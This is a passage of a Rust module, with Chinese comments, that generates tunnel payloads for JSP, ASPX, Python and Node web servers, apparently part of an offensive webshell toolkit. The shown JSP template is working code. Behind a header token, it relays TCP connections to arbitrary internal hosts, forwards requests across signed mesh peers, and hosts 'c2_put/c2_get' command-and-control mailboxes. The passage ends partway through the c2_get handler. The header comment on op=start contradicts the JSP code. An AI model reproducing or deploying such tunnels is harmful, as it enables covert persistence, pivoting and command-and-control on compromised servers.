//! P5 其它运行时隧道端点模板（JSP / ASPX / Python / Node）。
//!
//! 所有端点共享与 PHP 端点相同的 HTTP DualChannel 协议：
//! `?op=ping|resolve|probe_stream|push|pull|stop|destroy|start` + `X-DSW-Tunnel-Token` 头。
//! 非 PHP 端点当前实现旧版「每 pull 窗口」TCP 中继（无常驻 daemon）：
//! `?op=start` 返回 `ok=false`，客户端自动回落非持久模式；SOCKS5 UDP/BIND 需常驻 daemon，
//! 在非 PHP 端点上会回 `rep=0x07`，TCP CONNECT / `tunnel_forward_once` 正常可用。
//!
//! - **JSP**：单文件 JSP 页面，Servlet 容器直接执行；使用 `SocketChannel` 非阻塞中继。
//! - **ASPX**：单文件 ASP.NET 页面（C#），IIS/ASP.NET 直接执行；`Socket` 非阻塞中继。
//! - **Python**：CGI 脚本（`#!/usr/bin/env python3`）；部署后需可执行位（部署器尽力 chmod）。
//! - **Node**：同时支持 CGI（`REQUEST_METHOD` 环境）与独立 HTTP 服务（`node endpoint.js [port]`）。

/// 隧道端点运行时（按 Shell 协议或 endpoint 后缀判定）。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum TunnelRuntime {
    Php,
    Jsp,
    AspNet,
    Python,
    Node,
}

impl TunnelRuntime {
    pub(crate) fn from_protocol_id(id: &str) -> Option<Self> {
        match id {
            "builtin.php.v1" => Some(Self::Php),
            "builtin.jsp.v1" => Some(Self::Jsp),
            "builtin.aspnet.v1" => Some(Self::AspNet),
            "builtin.python.v1" => Some(Self::Python),
            "builtin.node.v1" => Some(Self::Node),
            _ => None,
        }
    }

    pub(crate) fn from_endpoint(endpoint: &str) -> Option<Self> {
        let path = endpoint
            .split(['?', '#'])
            .next()
            .unwrap_or(endpoint)
            .to_ascii_lowercase();
        if path.ends_with(".php") {
            Some(Self::Php)
        } else if path.ends_with(".jsp") {
            Some(Self::Jsp)
        } else if path.ends_with(".aspx") || path.ends_with(".ashx") {
            Some(Self::AspNet)
        } else if path.ends_with(".py") {
            Some(Self::Python)
        } else if path.ends_with(".js") {
            Some(Self::Node)
        } else {
            None
        }
    }

    pub(crate) fn label(self) -> &'static str {
        match self {
            Self::Php => "PHP",
            Self::Jsp => "JSP",
            Self::AspNet => "ASPX",
            Self::Python => "Python",
            Self::Node => "Node",
        }
    }

    pub(crate) fn extension(self) -> &'static str {
        match self {
            Self::Php => "php",
            Self::Jsp => "jsp",
            Self::AspNet => "aspx",
            Self::Python => "py",
            Self::Node => "js",
        }
    }
}

/// 生成非 PHP 运行时的隧道端点载荷（令牌只以 SHA-256 哈希嵌入）。
pub(crate) fn build_payload(runtime: TunnelRuntime, token_hash: &str) -> Option<String> {
    let template = match runtime {
        TunnelRuntime::Jsp => JSP_TUNNEL_TEMPLATE,
        TunnelRuntime::AspNet => ASPX_TUNNEL_TEMPLATE,
        TunnelRuntime::Python => PYTHON_TUNNEL_TEMPLATE,
        TunnelRuntime::Node => NODE_TUNNEL_TEMPLATE,
        TunnelRuntime::Php => return None,
    };
    Some(template.replace("__TOKEN_HASH__", token_hash))
}

const JSP_TUNNEL_TEMPLATE: &str = r###"<%@ page language="java" session="false" trimDirectiveWhitespaces="true" import="java.io.*,java.net.*,java.security.*,java.nio.*,java.nio.channels.*,java.nio.charset.StandardCharsets,java.util.*,java.util.regex.*,javax.crypto.*,javax.crypto.spec.*" %><%!
static final String TOKEN_HASH = "__TOKEN_HASH__";
static final int MAX_FRAME = 16384;
static final int INIT_WIN = 262144;
static final int MAX_PUSH = 1048576;
static final int MBOX_MAX_MESSAGES = 64;
static final int MBOX_MAX_BYTES = 1048576;
static final int MBOX_MAX_MESSAGE = 262144;
static final int MBOX_TTL_SECS = 300;
static final Object QLOCK = new Object();
static final Object MAILLOCK = new Object();
static final byte[] EMPTY = new byte[0];

static String qBase() {
    String dir = System.getProperty("java.io.tmpdir");
    if (dir == null || dir.isEmpty()) dir = ".";
    return dir + File.separator + "dsw_t_" + TOKEN_HASH.substring(0, 24);
}
static String toHex(byte[] data) {
    StringBuilder sb = new StringBuilder();
    for (int i = 0; i < data.length; i++) {
        int v = data[i] & 255;
        if (v < 16) sb.append('0');
        sb.append(Integer.toHexString(v));
    }
    return sb.toString();
}
static boolean authToken(String token) {
    if (token == null) return false;
    try {
        byte[] digest = MessageDigest.getInstance("SHA-256").digest(token.getBytes(StandardCharsets.UTF_8));
        return MessageDigest.isEqual(toHex(digest).getBytes(StandardCharsets.US_ASCII),
                TOKEN_HASH.getBytes(StandardCharsets.US_ASCII));
    } catch (Exception e) {
        return false;
    }
}
static boolean appendQueue(String base, byte[] data) {
    synchronized (QLOCK) {
        FileOutputStream fos = null;
        try {
            fos = new FileOutputStream(base, true);
            fos.write(data);
            fos.flush();
            return true;
        } catch (Exception e) {
            return false;
        } finally {
            if (fos != null) try { fos.close(); } catch (Exception e) {}
        }
    }
}
static byte[] takeQueue(String base) {
    synchronized (QLOCK) {
        RandomAccessFile raf = null;
        try {
            File file = new File(base);
            if (!file.exists()) return EMPTY;
            raf = new RandomAccessFile(file, "rw");
            long len = raf.length();
            if (len <= 0) return EMPTY;
            byte[] data = new byte[(int) Math.min(len, 1024L * 1024L)];
            int off = 0;
            while (off < data.length) {
                int n = raf.read(data, off, data.length - off);
                if (n < 0) break;
                off += n;
            }
            raf.setLength(0);
            return off == data.length ? data : Arrays.copyOf(data, off);
        } catch (Exception e) {
            return EMPTY;
        } finally {
            if (raf != null) try { raf.close(); } catch (Exception e) {}
        }
    }
}
static class DswMailMsg {
    long id;
    long ts;
    String data;
    DswMailMsg(long id, long ts, String data) {
        this.id = id;
        this.ts = ts;
        this.data = data;
    }
}
static class DswMailState {
    long next = 1;
    List<DswMailMsg> msgs = new ArrayList<DswMailMsg>();
}
static DswMailState dswMailLoad(String base) {
    DswMailState state = new DswMailState();
    File file = new File(base + ".mailbox");
    if (!file.isFile()) return state;
    BufferedReader br = null;
    try {
        br = new BufferedReader(new InputStreamReader(new FileInputStream(file), StandardCharsets.UTF_8));
        String line;
        boolean first = true;
        List<DswMailMsg> raw = new ArrayList<DswMailMsg>();
        while ((line = br.readLine()) != null) {
            if (first) {
                first = false;
                try { state.next = Math.max(1L, Long.parseLong(line.trim())); }
                catch (Exception e) { state.next = 1L; }
                continue;
            }
            if (line.isEmpty()) continue;
            String[] parts = line.split("\\|", -1);
            if (parts.length != 3) continue;
            try {
                raw.add(new DswMailMsg(Long.parseLong(parts[0]), Long.parseLong(parts[1]), parts[2]));
            } catch (Exception e) {}
        }
        long now = System.currentTimeMillis() / 1000L;
        long bytes = 0;
        for (int i = 0; i < raw.size(); i++) {
            DswMailMsg m = raw.get(i);
            if (now - m.ts > MBOX_TTL_SECS) continue;
            state.msgs.add(m);
            bytes += ((long) m.data.length() * 3L) / 4L;
        }
        while (state.msgs.size() > MBOX_MAX_MESSAGES || bytes > MBOX_MAX_BYTES) {
            DswMailMsg old = state.msgs.remove(0);
            bytes -= ((long) old.data.length() * 3L) / 4L;
        }
    } catch (Exception e) {
    } finally {
        if (br != null) try { br.close(); } catch (Exception e) {}
    }
    return state;
}
static boolean dswMailSave(String base, DswMailState state) {
    File tmp = new File(base + ".mailbox.tmp");
    File target = new File(base + ".mailbox");
    FileOutputStream fos = null;
    try {
        StringBuilder sb = new StringBuilder();
        sb.append(state.next).append('\n');
        for (int i = 0; i < state.msgs.size(); i++) {
            DswMailMsg m = state.msgs.get(i);
            sb.append(m.id).append('|').append(m.ts).append('|').append(m.data).append('\n');
        }
        fos = new FileOutputStream(tmp);
        fos.write(sb.toString().getBytes(StandardCharsets.UTF_8));
        fos.flush();
        fos.close();
        fos = null;
        if (target.exists()) target.delete();
        return tmp.renameTo(target);
    } catch (Exception e) {
        return false;
    } finally {
        if (fos != null) try { fos.close(); } catch (Exception e) {}
    }
}
static String dswEnv(String name) {
    String v = System.getenv(name);
    return v == null ? "" : v.trim();
}
static String dswMeshConfigText() {
    String node = dswEnv("DSW_MESH_NODE");
    String path = dswEnv("DSW_MESH_CONFIG");
    if (node.isEmpty() || path.isEmpty()) return null;
    File f = new File(path);
    if (!f.isFile()) return null;
    FileInputStream fis = null;
    try {
        fis = new FileInputStream(f);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] b = new byte[4096];
        int n;
        while ((n = fis.read(b)) > 0) bos.write(b, 0, n);
        return new String(bos.toByteArray(), StandardCharsets.UTF_8);
    } catch (Exception e) {
        return null;
    } finally {
        if (fis != null) try { fis.close(); } catch (Exception e) {}
    }
}
static String dswMeshSecret(String text) {
    Matcher m = Pattern.compile("\"secret\"\\s*:\\s*\"([^\"]+)\"").matcher(text);
    return m.find() ? m.group(1) : "";
}
static Map<String, String> dswMeshPeers(String text) {
    Map<String, String> map = new LinkedHashMap<String, String>();
    Matcher block = Pattern.compile("\"peers\"\\s*:\\s*\\{([^}]*)\\}").matcher(text);
    if (block.find()) {
        Matcher m = Pattern.compile("\"([^\"]+)\"\\s*:\\s*\"([^\"]+)\"").matcher(block.group(1));
        while (m.find()) map.put(m.group(1), m.group(2));
    }
    return map;
}
static String dswMeshHmac(String secret, String message) {
    try {
        Mac mac = Mac.getInstance("HmacSHA256");
        mac.init(new SecretKeySpec(secret.getBytes(StandardCharsets.UTF_8), "HmacSHA256"));
        byte[] raw = mac.doFinal(message.getBytes(StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < raw.length; i++) {
            int v = raw[i] & 255;
            if (v < 16) sb.append('0');
            sb.append(Integer.toHexString(v));
        }
        return sb.toString();
    } catch (Exception e) { return ""; }
}
static boolean dswMeshEqual(String a, String b) {
    return a != null && b != null && MessageDigest.isEqual(
            a.getBytes(StandardCharsets.UTF_8), b.getBytes(StandardCharsets.UTF_8));
}
static void dswMeshForward(String peerUrl, String selfNode, String secret, String owner,
        HttpServletRequest request, HttpServletResponse response) {
    HttpURLConnection conn = null;
    InputStream in = null;
    try {
        URL url = new URL(peerUrl);
        String scheme = url.getProtocol().toLowerCase();
        if (!scheme.equals("http") && !scheme.equals("https")) throw new Exception("bad scheme");
        String path = url.getPath();
        if (path == null || path.isEmpty()) path = "/";
        String q = request.getQueryString();
        String target = path + ((q != null && !q.isEmpty()) ? "?" + q : "");
        String method = request.getMethod().toUpperCase();
        byte[] body = new byte[0];
        if (method.equals("POST")) {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            InputStream rin = request.getInputStream();
            byte[] b = new byte[8192];
            int n;
            while ((n = rin.read(b)) > 0) bos.write(b, 0, n);
            body = bos.toByteArray();
        }
        long ts = System.currentTimeMillis() / 1000L;
        String sig = dswMeshHmac(secret, method + "\n" + target + "\n" + ts + "\n" + selfNode);
        String authority = url.getHost();
        int port = url.getPort() > 0 ? url.getPort() : url.getDefaultPort();
        if (port > 0 && !((scheme.equals("http") && port == 80) || (scheme.equals("https") && port == 443))) {
            authority = authority + ":" + port;
        }
        URL full = new URL(scheme + "://" + authority + target);
        conn = (HttpURLConnection) full.openConnection();
        conn.setRequestMethod(method);
        conn.setInstanceFollowRedirects(false);
        conn.setUseCaches(false);
        conn.setConnectTimeout(5000);
        conn.setReadTimeout(30000);
        conn.setRequestProperty("X-DSW-Mesh-Node", owner);
        conn.setRequestProperty("X-DSW-Mesh-From", selfNode);
        conn.setRequestProperty("X-DSW-Mesh-Ts", String.valueOf(ts));
        conn.setRequestProperty("X-DSW-Mesh-Sig", sig);
        conn.setRequestProperty("Accept-Encoding", "identity");
        String tok = request.getHeader("X-DSW-Tunnel-Token");
        if (tok != null) conn.setRequestProperty("X-DSW-Tunnel-Token", tok);
        String ct = request.getContentType();
        if (ct != null) conn.setRequestProperty("Content-Type", ct);
        if (method.equals("POST")) {
            conn.setDoOutput(true);
            conn.setFixedLengthStreamingMode(body.length);
            java.io.OutputStream os = conn.getOutputStream();
            os.write(body);
            os.flush();
            os.close();
        }
        int status = conn.getResponseCode();
        response.setStatus(status);
        boolean gotOwner = false;
        Map<String, List<String>> headers = conn.getHeaderFields();
        if (headers != null) {
            for (Map.Entry<String, List<String>> e : headers.entrySet()) {
                String name = e.getKey();
                if (name == null) continue;
                String lower = name.toLowerCase();
                if (lower.equals("connection") || lower.equals("transfer-encoding")
                        || lower.equals("content-length") || lower.equals("keep-alive")
                        || lower.equals("server") || lower.equals("date")
                        || lower.equals("x-powered-by")) continue;
                if (lower.equals("x-dsw-mesh-node")) gotOwner = true;
                List<String> vals = e.getValue();
                if (vals != null) {
                    for (String v : vals) response.addHeader(name, v);
                }
            }
        }
        if (!gotOwner) response.setHeader("X-DSW-Mesh-Node", owner);
        response.setHeader("Cache-Control", "no-store");
        response.setHeader("X-Accel-Buffering", "no");
        try {
            in = status >= 400 ? conn.getErrorStream() : conn.getInputStream();
        } catch (Exception e) { in = null; }
        if (in == null) {
            try { in = conn.getInputStream(); } catch (Exception e) { in = null; }
        }
        ServletOutputStream so = response.getOutputStream();
        if (in != null) {
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) {
                so.write(buf, 0, n);
                so.flush();
            }
        }
        so.flush();
    } catch (Exception e) {
        try {
            response.setStatus(502);
            response.setHeader("X-DSW-Mesh-Node", selfNode);
            response.setContentType("text/plain");
            ServletOutputStream errOut = response.getOutputStream();
            errOut.write("MESH_PEER_UNAVAILABLE".getBytes(StandardCharsets.UTF_8));
            errOut.flush();
        } catch (Exception e2) {}
    } finally {
        if (in != null) try { in.close(); } catch (Exception e) {}
        if (conn != null) try { conn.disconnect(); } catch (Exception e) {}
    }
}
static int readI32(byte[] b, int off) {
    return ((b[off] & 255) << 24) | ((b[off + 1] & 255) << 16)
            | ((b[off + 2] & 255) << 8) | (b[off + 3] & 255);
}
static long readU32(byte[] b, int off) {
    return (((long) readI32(b, off)) & 0xffffffffL);
}
static void putU32(ByteArrayOutputStream out, long value) {
    int v = (int) value;
    out.write((v >>> 24) & 255);
    out.write((v >>> 16) & 255);
    out.write((v >>> 8) & 255);
    out.write(v & 255);
}
static byte[] u32(long value) {
    byte[] b = new byte[4];
    int v = (int) value;
    b[0] = (byte) ((v >>> 24) & 255);
    b[1] = (byte) ((v >>> 16) & 255);
    b[2] = (byte) ((v >>> 8) & 255);
    b[3] = (byte) (v & 255);
    return b;
}
static void enc(ByteArrayOutputStream out, byte[] tid, int typ, int sid, int seq, byte[] payload) {
    out.write(1);
    out.write(typ);
    out.write(0);
    out.write(0);
    if (tid != null && tid.length == 8) out.write(tid, 0, 8);
    else out.write(new byte[8], 0, 8);
    putU32(out, sid);
    putU32(out, seq);
    putU32(out, payload == null ? 0 : payload.length);
    if (payload != null) out.write(payload, 0, payload.length);
}
static byte[] concat(byte[] a, byte[] b) {
    if (a == null || a.length == 0) return b;
    if (b == null || b.length == 0) return a;
    byte[] out = new byte[a.length + b.length];
    System.arraycopy(a, 0, out, 0, a.length);
    System.arraycopy(b, 0, out, a.length, b.length);
    return out;
}
static boolean badTarget(String target) {
    if (target == null || target.isEmpty()) return true;
    for (int i = 0; i < target.length(); i++) {
        char c = target.charAt(i);
        if (c <= 31 || Character.isWhitespace(c)) return true;
    }
    return false;
}
static class DswStream {
    SocketChannel ch;
    byte[] tid;
    int sid;
    int seq = 1;
    long sendWindow;
    long recvWindow = INIT_WIN;
    long acked = 0;
    ByteArrayOutputStream out = new ByteArrayOutputStream();
    boolean clientFin = false;
    boolean targetFin = false;
    boolean shut = false;
    DswStream(SocketChannel ch, byte[] tid, int sid, long sendWindow) {
        this.ch = ch;
        this.tid = tid;
        this.sid = sid;
        this.sendWindow = sendWindow;
    }
    void close() {
        try { ch.close(); } catch (Exception e) {}
    }
}
static DswStream openTarget(String target, byte[] tid, int sid, long pw) {
    try {
        String host;
        int port;
        if (target.startsWith("[")) {
            int end = target.indexOf(']');
            if (end <= 0) return null;
            host = target.substring(1, end);
            port = Integer.parseInt(target.substring(end + 2));
        } else {
            int idx = target.lastIndexOf(':');
            if (idx <= 0) return null;
            host = target.substring(0, idx);
            port = Integer.parseInt(target.substring(idx + 1));
        }
        if (host.isEmpty() || port <= 0 || port > 65535) return null;
        SocketChannel ch = SocketChannel.open();
        ch.socket().connect(new InetSocketAddress(host, port), 5000);
        ch.configureBlocking(false);
        return new DswStream(ch, tid, sid, pw);
    } catch (Exception e) {
        return null;
    }
}
static String jsonEsc(String text) {
    if (text == null) return "";
    StringBuilder sb = new StringBuilder();
    for (int i = 0; i < text.length(); i++) {
        char c = text.charAt(i);
        if (c == '"' || c == '\\') sb.append('\\').append(c);
        else if (c == '\n') sb.append("\\n");
        else if (c == '\r') sb.append("\\r");
        else if (c == '\t') sb.append("\\t");
        else if (c >= 32) sb.append(c);
    }
    return sb.toString();
}
static final Object PERSIST_LOCK = new Object();
static long PERSIST_GEN = 0;
static final class DswCursorMismatch extends Exception {
    DswCursorMismatch() { super("cursor"); }
}
static final class DswPersistState {
    Map<Integer, DswStream> streams = new HashMap<Integer, DswStream>();
    ByteArrayOutputStream outbox = new ByteArrayOutputStream();
    long outBase = 0;
    byte[] inbuf = EMPTY;
    boolean initialized = false;
}
static DswPersistState PERSIST = new DswPersistState();
static void dswResetPersist() {
    synchronized (PERSIST_LOCK) {
        PERSIST_GEN++;
        for (DswStream st : PERSIST.streams.values()) st.close();
        PERSIST.streams.clear();
        PERSIST.outbox.reset();
        PERSIST.outBase = 0;
        PERSIST.inbuf = EMPTY;
        PERSIST.initialized = true;
    }
}
static long dswPersistentBegin(long cursor) throws DswCursorMismatch {
    synchronized (PERSIST_LOCK) {
        PERSIST.initialized = true;
        long end = PERSIST.outBase + (long) PERSIST.outbox.size();
        if (cursor < PERSIST.outBase || cursor > end) throw new DswCursorMismatch();
        long cut = cursor - PERSIST.outBase;
        if (cut > 0) {
            byte[] all = PERSIST.outbox.toByteArray();
            PERSIST.outbox.reset();
            PERSIST.outbox.write(all, (int) cut, all.length - (int) cut);
            PERSIST.outBase = cursor;
        }
        return PERSIST_GEN;
    }
}
static void dswPersistentLoop(String base, long cursor, int maxMs, long gen, ServletOutputStream so) {
    long sentPos = cursor;
    boolean sawOpen = false;
    long deadline = System.currentTimeMillis() + maxMs;
    while (System.currentTimeMillis() < deadline) {
        if (new File(base + ".stop").exists()) break;
        byte[] chunk = null;
        boolean emptyAfterOpen = false;
        boolean aborted = false;
        synchronized (PERSIST_LOCK) {
            if (PERSIST_GEN != gen) {
                aborted = true;
            } else {
                byte[] data = concat(PERSIST.inbuf, takeQueue(base));
                int off = 0;
                int total = data.length;
                while (total - off >= 24) {
                    if ((data[off] & 255) != 1) { off = total; break; }
                    int typ = data[off + 1] & 255;
                    byte[] tid = Arrays.copyOfRange(data, off + 4, off + 12);
                    int sid = readI32(data, off + 12);
                    int seq = readI32(data, off + 16);
                    int plen = readI32(data, off + 20);
                    if (plen < 0 || plen > 65536 || off + 24 + plen > total) break;
                    byte[] payload = Arrays.copyOfRange(data, off + 24, off + 24 + plen);
                    off += 24 + plen;
                    if (typ == 7) { enc(PERSIST.outbox, tid, 7, 0, 0, EMPTY); continue; }
                    if (typ == 1) {
                        sawOpen = true;
                        if (PERSIST.streams.containsKey(sid) || plen < 4) {
                            enc(PERSIST.outbox, tid, 6, sid, 0, EMPTY);
                            continue;
                        }
                        long pw = readU32(payload, 0);
                        String target = new String(payload, 4, plen - 4, StandardCharsets.UTF_8).trim();
                        if (badTarget(target)) {
                            enc(PERSIST.outbox, tid, 6, sid, 0, EMPTY);
                            continue;
                        }
                        DswStream st = openTarget(target, tid, sid, pw);
                        if (st == null) {
                            enc(PERSIST.outbox, tid, 6, sid, 0, EMPTY);
                            continue;
                        }
                        PERSIST.streams.put(sid, st);
                        enc(PERSIST.outbox, tid, 2, sid, 0, u32(INIT_WIN));
                        continue;
                    }
                    DswStream st = PERSIST.streams.get(sid);
                    if (st == null) continue;
                    if (typ == 3) {
                        st.recvWindow -= plen;
                        st.out.write(payload, 0, plen);
                    } else if (typ == 4 && plen == 4) {
                        st.sendWindow += readU32(payload, 0);
                    } else if (typ == 5) {
                        st.clientFin = true;
                    } else if (typ == 6) {
                        st.close();
                        PERSIST.streams.remove(sid);
                    }
                }
                if (off < total) PERSIST.inbuf = Arrays.copyOfRange(data, off, total);
                else PERSIST.inbuf = EMPTY;
                Iterator<Map.Entry<Integer, DswStream>> it = PERSIST.streams.entrySet().iterator();
                while (it.hasNext()) {
                    DswStream st = it.next().getValue();
                    if (st.out.size() > 0) {
                        byte[] arr = st.out.toByteArray();
                        st.out.reset();
                        try {
                            ByteBuffer wb = ByteBuffer.wrap(arr);
                            int written = st.ch.write(wb);
                            if (written > 0) {
                                st.acked += written;
                                if (written < arr.length) st.out.write(arr, written, arr.length - written);
                                if (st.acked >= INIT_WIN / 2) {
                                    long delta = st.acked;
                                    st.acked = 0;
                                    st.recvWindow += delta;
                                    enc(PERSIST.outbox, st.tid, 4, st.sid, 0, u32(delta));
                                }
                            } else {
                                st.out.write(arr, 0, arr.length);
                            }
                        } catch (Exception e) {
                            enc(PERSIST.outbox, st.tid, 6, st.sid, 0, EMPTY);
                            st.close();
                            it.remove();
                            continue;
                        }
                    }
                    if (st.clientFin && st.out.size() == 0 && !st.shut) {
                        try { st.ch.socket().shutdownOutput(); } catch (Exception e) {}
                        st.shut = true;
                    }
                    if (!st.targetFin && st.sendWindow > 0 && PERSIST.outbox.size() < 262144) {
                        try {
                            int want = (int) Math.min(MAX_FRAME, st.sendWindow);
                            ByteBuffer rb = ByteBuffer.allocate(want);
                            int n = st.ch.read(rb);
                            if (n < 0) {
                                enc(PERSIST.outbox, st.tid, 5, st.sid, st.seq++, EMPTY);
                                st.targetFin = true;
                            } else if (n > 0) {
                                st.sendWindow -= n;
                                enc(PERSIST.outbox, st.tid, 3, st.sid, st.seq++, Arrays.copyOf(rb.array(), n));
                            }
                        } catch (Exception e) {
                            enc(PERSIST.outbox, st.tid, 6, st.sid, 0, EMPTY);
                            st.close();
                            it.remove();
                            continue;
                        }
                    }
                    if (st.targetFin && st.clientFin && st.out.size() == 0) {
                        st.close();
                        it.remove();
                    }
                }
                long end = PERSIST.outBase + (long) PERSIST.outbox.size();
                if (end > sentPos) {
                    byte[] all = PERSIST.outbox.toByteArray();
                    int from = (int) (sentPos - PERSIST.outBase);
                    chunk = Arrays.copyOfRange(all, from, all.length);
                    sentPos = end;
                }
                emptyAfterOpen = sawOpen && PERSIST.streams.isEmpty();
            }
        }
        if (aborted) break;
        if (chunk != null && chunk.length > 0) {
            try {
                so.write(chunk);
                so.flush();
            } catch (Exception e) {
                break;
            }
        }
        if (emptyAfterOpen) break;
        try { Thread.sleep(10); } catch (Exception e) {}
    }
}
%><%
String tk = request.getHeader("X-DSW-Tunnel-Token");
if (!authToken(tk)) {
    response.setStatus(403);
    response.setContentType("text/plain");
    out.print("AUTH_FAIL");
    return;
}
String op = request.getParameter("op");
if (op == null || op.isEmpty()) op = "ping";
String base = qBase();
response.setHeader("Cache-Control", "no-store");
response.setHeader("X-Accel-Buffering", "no");
String dswMeshNode = dswEnv("DSW_MESH_NODE");
String dswMeshText = dswMeshConfigText();
if (!dswMeshNode.isEmpty() && dswMeshText != null) {
    String dswMeshSecret = dswMeshSecret(dswMeshText);
    if (!dswMeshSecret.isEmpty()) {
        String dswMeshFrom = request.getHeader("X-DSW-Mesh-From");
        if (dswMeshFrom != null) dswMeshFrom = dswMeshFrom.trim(); else dswMeshFrom = "";
        if (!dswMeshFrom.isEmpty()) {
            String dswMeshTs = request.getHeader("X-DSW-Mesh-Ts");
            if (dswMeshTs != null) dswMeshTs = dswMeshTs.trim(); else dswMeshTs = "";
            String dswMeshSig = request.getHeader("X-DSW-Mesh-Sig");
            if (dswMeshSig != null) dswMeshSig = dswMeshSig.trim(); else dswMeshSig = "";
            String dswMeshUri = request.getRequestURI();
            String dswMeshQs = request.getQueryString();
            if (dswMeshQs != null && !dswMeshQs.isEmpty()) dswMeshUri = dswMeshUri + "?" + dswMeshQs;
            String dswMeshMethod = request.getMethod().toUpperCase();
            String dswMeshExpect = dswMeshHmac(dswMeshSecret,
                    dswMeshMethod + "\n" + dswMeshUri + "\n" + dswMeshTs + "\n" + dswMeshFrom);
            boolean dswMeshFresh = false;
            try {
                long dswTs = Long.parseLong(dswMeshTs);
                dswMeshFresh = Math.abs(System.currentTimeMillis() / 1000L - dswTs) <= 300;
            } catch (Exception e) {}
            if (!dswMeshFresh || !dswMeshEqual(dswMeshExpect, dswMeshSig)) {
                response.setStatus(403);
                response.setContentType("text/plain");
                out.print("MESH_AUTH_FAIL");
                return;
            }
        }
        String dswOwner = request.getHeader("X-DSW-Mesh-Node");
        if (dswOwner != null) dswOwner = dswOwner.trim(); else dswOwner = "";
        if (!dswOwner.isEmpty() && !dswOwner.equals(dswMeshNode)) {
            Map<String, String> dswPeers = dswMeshPeers(dswMeshText);
            String dswPeer = dswPeers.get(dswOwner);
            if (dswPeer == null || dswPeer.trim().isEmpty()) {
                response.setStatus(502);
                response.setHeader("X-DSW-Mesh-Node", dswMeshNode);
                response.setContentType("text/plain");
                out.print("MESH_PEER_UNAVAILABLE");
                return;
            }
            dswMeshForward(dswPeer.trim(), dswMeshNode, dswMeshSecret, dswOwner, request, response);
            return;
        }
        response.setHeader("X-DSW-Mesh-Node", dswMeshNode);
    }
}
if (op.equals("ping")) {
    response.setContentType("application/json");
    out.print("{\"ok\":true,\"runtime\":\"jsp\"}");
    return;
}
if (op.equals("start")) {
    response.setContentType("application/json");
    dswResetPersist();
    out.print("{\"ok\":true,\"persistent\":true,\"fresh\":true}");
    return;
}
if (op.equals("resolve")) {
    response.setContentType("application/json");
    String host = request.getParameter("host");
    if (host == null) host = "";
    host = host.trim();
    if (host.isEmpty() || host.length() > 253 || badTarget(host)) {
        out.print("{\"ok\":false,\"error\":\"bad host\"}");
        return;
    }
    LinkedHashSet<String> ips = new LinkedHashSet<String>();
    try {
        InetAddress[] all = InetAddress.getAllByName(host);
        for (int i = 0; i < all.length; i++) {
            String ip = all[i].getHostAddress();
            int pct = ip.indexOf('%');
            if (pct >= 0) ip = ip.substring(0, pct);
            ips.add(ip);
        }
    } catch (Exception e) {}
    StringBuilder sb = new StringBuilder();
    sb.append("{\"ok\":true,\"ips\":[");
    boolean first = true;
    for (String ip : ips) {
        if (!first) sb.append(',');
        first = false;
        sb.append('"').append(jsonEsc(ip)).append('"');
    }
    sb.append("]}");
    out.print(sb.toString());
    return;
}
if (op.equals("probe_stream")) {
    response.setContentType("application/octet-stream");
    ServletOutputStream so = response.getOutputStream();
    so.write("DSW_PROBE:0\n".getBytes(StandardCharsets.UTF_8));
    so.flush();
    Thread.sleep(150);
    so.write("DSW_PROBE:1\n".getBytes(StandardCharsets.UTF_8));
    so.flush();
    return;
}
if (op.equals("push")) {
    response.setContentType("application/json");
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
        out.print("{\"ok\":false,\"error\":\"POST required\"}");
        return;
    }
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    InputStream in = request.getInputStream();
    byte[] buf = new byte[8192];
    int n;
    try {
        while ((n = in.read(buf)) > 0) {
            if (bos.size() + n > MAX_PUSH) {
                out.print("{\"ok\":false,\"error\":\"too large\"}");
                return;
            }
            bos.write(buf, 0, n);
        }
    } catch (Exception e) {}
    byte[] body = bos.toByteArray();
    boolean ok = appendQueue(base, body);
    out.print("{\"ok\":" + ok + ",\"bytes\":" + body.length + "}");
    return;
}
if (op.equals("stop")) {
    response.setContentType("application/json");
    try { FileOutputStream fos = new FileOutputStream(base + ".stop"); fos.write(49); fos.close(); } catch (Exception e) {}
    out.print("{\"ok\":true}");
    return;
}
if (op.equals("destroy")) {
    response.setContentType("application/json");
    dswResetPersist();
    synchronized (QLOCK) {
        new File(base).delete();
        new File(base + ".stop").delete();
    }
    synchronized (MAILLOCK) {
        new File(base + ".mailbox").delete();
        new File(base + ".mailbox.tmp").delete();
        new File(base + ".mailbox.lock").delete();
    }
    out.print("{\"ok\":true}");
    return;
}
if (op.equals("c2_put")) {
    response.setContentType("application/json");
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
        out.print("{\"ok\":false,\"error\":\"POST required\"}");
        return;
    }
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    InputStream in = request.getInputStream();
    byte[] buf = new byte[8192];
    int n;
    boolean tooLarge = false;
    try {
        while ((n = in.read(buf)) > 0) {
            if (bos.size() + n > MBOX_MAX_MESSAGE) { tooLarge = true; break; }
            bos.write(buf, 0, n);
        }
    } catch (Exception e) {}
    if (tooLarge) {
        out.print("{\"ok\":false,\"error\":\"too large\"}");
        return;
    }
    byte[] body = bos.toByteArray();
    if (body.length == 0) {
        out.print("{\"ok\":false,\"error\":\"empty message\"}");
        return;
    }
    synchronized (MAILLOCK) {
        DswMailState state = dswMailLoad(base);
        long id = state.next;
        state.next = id + 1;
        state.msgs.add(new DswMailMsg(id, System.currentTimeMillis() / 1000L,
                Base64.getEncoder().encodeToString(body)));
        long bytes = 0;
        for (int i = 0; i < state.msgs.size(); i++) {
            bytes += ((long) state.msgs.get(i).data.length() * 3L) / 4L;
        }
        while (state.msgs.size() > MBOX_MAX_MESSAGES || bytes > MBOX_MAX_BYTES) {
            DswMailMsg old = state.msgs.remove(0);
            bytes -= ((long) old.data.length() * 3L) / 4L;
        }
        boolean ok = dswMailSave(base, state);
        out.print("{\"ok\":" + ok + ",\"id\":" + id + ",\"count\":" + state.msgs.size() + "}");
    }
    return;
}
if (op.equals("c2_get")) {
    response.setContentType("application/json");
    long after = 0;
    try {
        String v = request.getParameter("after");
        if (v != null) after = Math.max(0L, Long.parseLong(v.trim()));
    } catch (Exception e) {}
    int limit = 16;
    try {
        String v = request.getParameter("limit");
        if (v != null) limit = Integer.parseInt(v.trim());
    } catch (Exception e) {}
